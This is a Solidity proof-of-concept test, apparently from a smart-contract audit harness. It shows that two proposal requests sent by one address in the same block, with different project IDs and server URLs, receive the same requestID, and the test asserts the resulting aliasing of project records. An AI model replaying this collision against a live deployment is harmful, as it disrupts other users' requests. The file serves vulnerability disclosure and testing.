// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = makeAddr("attacker");

        // same base64RecParam for both requests; different serverURL and different projectId
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        bytes32 project1 = keccak256("attacker-project-one");
        bytes32 project2 = keccak256("attacker-project-two");

        // Both transactions land in the same block (same block.timestamp).
        // Each is a legitimate, distinct proposal request (different project, different server URL).
        vm.startPrank(attacker);
        bytes32 rid1 =
            blueprint.createProjectIDAndProposalRequest(project1, param, "https://server-one.crestal.network");
        bytes32 rid2 =
            blueprint.createProjectIDAndProposalRequest(project2, param, "https://server-two.crestal.network");
        vm.stopPrank();

        // Both calls succeeded (no revert), yet they must have derived the SAME requestID,
        // because the hash uses only (block.timestamp, userAddress, base64RecParam, chainid)
        // and omits serverURL and projectId.
        assertTrue(rid1 != bytes32(0), "first request failed");
        assertTrue(rid2 != bytes32(0), "second request failed");
        assertTrue(rid1 == rid2, "requestIDs are unique - no collision, claim not reproduced");

        // Onchain aliasing: two distinct projects now point to the identical requestID,
        // so the backend cannot distinguish or finalize the two requests separately.
        (, bytes32 req1,) = blueprint.getProjectInfo(project1);
        (, bytes32 req2,) = blueprint.getProjectInfo(project2);
        assertTrue(req1 == rid1, "project1 does not alias to collided requestID");
        assertTrue(req2 == rid1, "project2 does not alias to collided requestID");

        // latestProposalRequestID for the user is also overwritten/indistinguishable
        assertTrue(blueprint.getLatestProposalRequestID(attacker) == rid1, "latest requestID not aliased");

        _impact("request_id_collision", 1);
        _impact("same_block_duplicate_ids", 1);
    }
}
